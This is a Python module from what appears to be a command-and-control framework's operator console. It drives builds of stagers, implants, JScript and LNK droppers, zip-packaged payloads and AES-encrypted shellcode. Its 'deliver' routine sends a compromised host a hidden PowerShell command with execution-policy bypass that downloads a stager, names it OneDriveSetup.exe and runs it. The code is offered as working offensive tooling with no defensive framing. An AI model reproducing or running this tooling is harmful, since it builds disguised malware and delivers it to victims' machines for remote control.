"""BuildMixin — payload build, generate, and module reload commands."""

import sys
import time
from pathlib import Path

# ── Builder (bab package) ──────────────────────────────────────────────────────
_BUILDER_DIR  = Path(__file__).parent.parent / "builder"
_BACKDOORS_DIR = Path(__file__).parent.parent / "backdoors"

if str(_BUILDER_DIR) not in sys.path:
    sys.path.insert(0, str(_BUILDER_DIR))

try:
    from bab.config import (
        load_config  as load_build_cfg,
        save_config  as save_build_cfg,
        show_config  as show_build_cfg,
        edit_config  as edit_build_cfg,
        DEFAULT_CONFIG as _BUILD_DEFAULTS,
    )
    from bab.build    import build_all, build_stager, build_implant, encrypt_shellcode_file
    from bab.loader   import rebuild_stub as _rebuild_thornldr_stub  # no circular dep via cargo.py
    from bab.jscript  import do_stager as jscript_stager
    from bab.lnk      import do_lnk
    from bab.zip      import embed_in_zip
    from bab.generate import generate_implant, generate_station, list_generators
    HAS_BUILDER = True
except ImportError as _bab_err:
    HAS_BUILDER  = False
    _bab_err_str = str(_bab_err)
    _BUILD_DEFAULTS = {}

from .ui import ok, err, info, warn, bold, cyan, grey, table, fmt_ts
from .api import load_config, check


class BuildMixin:

    # ── Guards and config helpers ─────────────────────────────────────────────

    def _build_guard(self, require_cargo=False):
        if not HAS_BUILDER:
            err(f"Builder not available: {_bab_err_str}")
            err(f"Expected bab package at: {_BUILDER_DIR / 'bab'}")
            return False
        if require_cargo:
            import shutil, os
            cargo_bin = Path(os.environ.get("CARGO_HOME", Path.home() / ".cargo")) / "bin"
            if not shutil.which("cargo") and not (cargo_bin / "cargo").exists():
                err("cargo not found — Rust is not installed on this machine.")
                info("Build commands that compile (all, stager, implant) must run on the build machine.")
                info("Install Rust:  curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh")
                return False
        return True

    def _build_cfg(self):
        """Load build config, seeding station URL from active Thorn connection."""
        cfg       = load_build_cfg()
        thorn_cfg = load_config()
        if thorn_cfg:
            default_station = _BUILD_DEFAULTS.get("station", "http://127.0.0.1")
            if cfg.get("station") in ("", default_station):
                cfg["station"] = thorn_cfg["url"].rstrip("/")
                cfg["url"]     = cfg["station"]
        return cfg

    # ── build ─────────────────────────────────────────────────────────────────

    def do_build(self, arg):
        """build [config|all|stager|implant|jscript|lnk|zip|deliver|encrypt|server]  —  Payload builder"""
        parts = arg.strip().split()
        sub   = parts[0].lower() if parts else ""

        # Server-side build — no local Rust/builder required
        if sub == "server":
            self._do_build_server(parts[1:])
            return

        if not self._build_guard(): return
        dispatch = {
            "config":   self._do_build_config,
            "all":      self._do_build_all,
            "stager":   self._do_build_stager,
            "implant":  self._do_build_implant,
            "jscript":  self._do_build_jscript,
            "lnk":      self._do_build_lnk,
            "zip":      self._do_build_zip,
            "deliver":  self._do_build_deliver,
            "encrypt":  lambda: self._do_build_encrypt(parts[1:]),
            "thornldr": self._do_build_thornldr,
        }
        if sub in dispatch:
            dispatch[sub]()
        else:
            self._do_build_status()

    def _do_build_status(self):
        cfg  = self._build_cfg()
        show_build_cfg(cfg)
        subs = "config · all · stager · implant · jscript · lnk · zip · deliver · encrypt · server"
        print(f"  {bold('Subcommands:')}  {grey(subs)}\n")

    def _do_build_config(self):
        cfg       = self._build_cfg()
        thorn_cfg = load_config()
        if thorn_cfg and cfg.get("station") == thorn_cfg["url"].rstrip("/"):
            info(f"Station URL synced from Thorn connection: {cyan(cfg['station'])}")
        edit_build_cfg(cfg)

    def _do_build_all(self):
        if not self._build_guard(require_cargo=True): return
        build_all(self._build_cfg())

    def _do_build_stager(self):
        if not self._build_guard(require_cargo=True): return
        build_stager(self._build_cfg())

    def _do_build_implant(self):
        if not self._build_guard(require_cargo=True): return
        build_implant(self._build_cfg())

    def _do_build_thornldr(self):
        """Force-recompile the ThornLDR stub and update the cache."""
        if not self._build_guard(require_cargo=True): return
        _rebuild_thornldr_stub()

    def _do_build_jscript(self):
        jscript_stager(self._build_cfg())

    def _do_build_lnk(self):
        do_lnk(self._build_cfg())

    def _do_build_zip(self):
        cfg = self._build_cfg()
        build_all(cfg)
        embed_in_zip(cfg)

    def _do_build_deliver(self):
        """Download + execute stager on the active rat via PowerShell."""
        if not self._need_rat(): return
        cfg        = self._build_cfg()
        stager_url = cfg.get("stager_url", "")
        if not stager_url or stager_url == _BUILD_DEFAULTS.get("stager_url"):
            err("Stager URL not configured — run: build config")
            return
        s, url = self._session()
        if not s: return
        module_id = self._find_shell_module(s, url)
        if not module_id: return
        stager_filename = cfg.get("stager_filename", "OneDriveSetup.exe")
        ps = (
            f"$p='$env:TEMP\\{stager_filename}';"
            f"(New-Object Net.WebClient).DownloadFile('{stager_url}',$p);"
            f"Start-Process $p"
        )
        command = f'powershell -w hidden -ep bypass -c "{ps}"'
        info(f"Stager URL:  {cyan(stager_url)}")
        info(f"Target rat:  {cyan(self.active_rat[:32])}")
        task_id, _ = self._dispatch_task(s, url, module_id, {"command": command}, wait=False)
        if task_id:
            ok(f"Delivery task dispatched  {cyan(task_id)}")
            info(f"Run  {grey(f'output {task_id}')}  to verify execution")

    def _do_build_encrypt(self, args: list):
        """Encrypt a shellcode file with AES-256-CBC using the build config key/IV."""
        if not args:
            err("Usage: build encrypt <input_file> [output_file]")
            info("Encrypts a raw shellcode file so it can be served for the shellcode_load module.")
            info("The implant decrypts using the same key/IV as its C2 comms.")
            return
        input_path  = Path(args[0]).expanduser()
        output_path = Path(args[1]).expanduser() if len(args) > 1 else input_path.with_suffix(".enc")
        encrypt_shellcode_file(input_path, output_path, self._build_cfg())

    def _do_build_server(self, parts):
        """Submit a build to the C2 server and stream output as it runs."""
        build_type = parts[0] if parts else "all"
        if build_type not in ("all", "stager", "implant"):
            err("Usage: build server [all|stager|implant]")
            return
        s, url = self._session()
        if not s: return

        cfg = self._build_cfg()
        info(f"Submitting {cyan(build_type)} build to server  {grey(url)}")
        resp = check(s.post(f"{url}/api/build", json={"type": build_type, "config": cfg}))
        if not resp: return
        try:
            job_id = resp.json()["job_id"]
        except Exception:
            err(f"Unexpected response: {resp.text[:200]}")
            return
        info(f"Job  {cyan(job_id)}")
        print()

        seen = 0
        while True:
            time.sleep(2)
            r = check(s.get(f"{url}/api/build/{job_id}"))
            if not r: return
            try:
                data = r.json()
            except Exception:
                err("Unexpected poll response")
                return
            lines = data.get("lines", [])
            for line in lines[seen:]:
                print(f"  {grey(line)}")
            seen = len(lines)
            status = data.get("status", "running")
            if status != "running":
                break

        print()
        if status == "done":
            ok("Build completed")
            out_dir = Path(__file__).parent.parent / "backdoors"
            for art in data.get("artifacts", []):
                self._download_artifact(s, url, job_id, art["name"], out_dir)
        else:
            err("Build failed on server")

    def _download_artifact(self, s, url, job_id, filename, out_dir):
        r = s.get(f"{url}/api/build/{job_id}/artifact/{filename}")
        if not r.ok:
            err(f"Download failed: {filename}  HTTP {r.status_code}")
            return
        if "stager" in filename:
            dest = out_dir / "stagers" / filename
        elif filename in ("beacon.bin", "implant_patched.exe"):
            dest = out_dir / "implant" / filename
        else:
            dest = out_dir / filename
        dest.parent.mkdir(parents=True, exist_ok=True)
        dest.write_bytes(r.content)
        ok(f"  {dest.relative_to(out_dir.parent)}  ({len(r.content):,} bytes)")

    def complete_build(self, text, line, begidx, endidx):
        subs = ["config", "all", "stager", "implant", "jscript", "lnk", "zip", "deliver", "encrypt", "server"]
        if any(s in line for s in ["encrypt"]):
            return self._path_complete(text, line, begidx)
        return [s for s in subs if s.startswith(text)]

    # ── generate ──────────────────────────────────────────────────────────────

    def do_generate(self, arg):
        """generate [implant|station] [language]  —  Assemble a payload from component snippets"""
        if not self._build_guard(): return
        parts      = arg.strip().lower().split()
        generators = list_generators()

        if not parts:
            print(f"\n  {bold('Available generators:')}")
            for lang, types in generators.items():
                print(f"    {cyan(lang.lower()):<16}  {grey('  ·  '.join(types))}")
            print(f"\n  {grey('generate <language>'):<38}  build implant")
            print(f"  {grey('generate station <language>'):<38}  build station")
            print()
            return

        artifact = "implant"
        if parts[0] in ("implant", "station"):
            artifact = parts[0]
            parts    = parts[1:]

        if not parts:
            print(f"\n  {bold(f'Available {artifact} generators:')}")
            for lang, types in generators.items():
                if artifact in types:
                    print(f"    {cyan(lang.lower())}")
            print()
            return

        lang_input = parts[0]
        match      = next((l for l in generators if l.lower().startswith(lang_input)), None)
        if not match:
            err(f"Unknown language: {lang_input}")
            info("Available: " + "  ".join(l.lower() for l in generators))
            return

        if artifact not in generators.get(match, []):
            err(f"No {artifact} components available for {match}")
            return

        cfg = self._build_cfg()
        if artifact == "station":
            generate_station(match, cfg)
        else:
            generate_implant(match, cfg)

    # ── implants / stagers / stations listings ────────────────────────────────

    def _list_backdoor_dir(self, subdir: str, title: str, search: str = ""):
        """List files under backdoors/<subdir>/."""
        d = _BACKDOORS_DIR / subdir
        if not d.exists() or not any(d.iterdir()):
            info(f"No {title.lower()} found in backdoors/{subdir}/")
            return
        files = sorted(
            (f for f in d.iterdir() if f.is_file() and (not search or search in f.name)),
            key=lambda f: f.stat().st_mtime, reverse=True,
        )
        if not files:
            info(f"No {title.lower()} matching '{search}'")
            return
        rows = [[cyan(f.name), f"{f.stat().st_size:,} bytes", fmt_ts(f.stat().st_mtime * 1000)]
                for f in files]
        table(rows, ["Filename", "Size", "Generated"],
              title=f"{title}  {grey(f'({len(files)} files)')}")

    def do_implants(self, arg):
        """implants [search]  —  List generated implants"""
        self._list_backdoor_dir("implants", "Implants", arg.strip())

    def do_stagers(self, arg):
        """stagers [search]  —  List generated stagers"""
        self._list_backdoor_dir("stagers", "Stagers", arg.strip())

    def do_stations(self, arg):
        """stations [search]  —  List generated stations"""
        self._list_backdoor_dir("stations", "Stations", arg.strip())

    # ── shellcode ─────────────────────────────────────────────────────────────

    def do_shellcode(self, arg):
        """shellcode  —  List built shellcode files"""
        sc_dir = _BACKDOORS_DIR / "implant"
        if not sc_dir.exists() or not any(sc_dir.iterdir()):
            info("No shellcode found in backdoors/implant/")
            return
        files = sorted((f for f in sc_dir.iterdir() if f.is_file()),
                       key=lambda f: f.stat().st_mtime, reverse=True)
        if not files:
            info("No shellcode files in backdoors/implant/")
            return
        cfg  = load_config()
        base = cfg["url"].rstrip("/") if cfg else ""
        rows = [[cyan(f.name), f"{f.stat().st_size:,} bytes",
                 fmt_ts(f.stat().st_mtime * 1000),
                 grey(f"{base}/shellcode/{f.name}")] for f in files]
        table(rows, ["Filename", "Size", "Modified", "URL"],
              title="Shellcode files")

    # ── reload ────────────────────────────────────────────────────────────────

    def do_reload(self, arg):
        """reload  —  Reload modules from disk"""
        s, url = self._session()
        if not s: return
        resp = check(s.put(f"{url}/api/reload_modules"))
        if resp:
            ok("Modules reloaded from disk.")
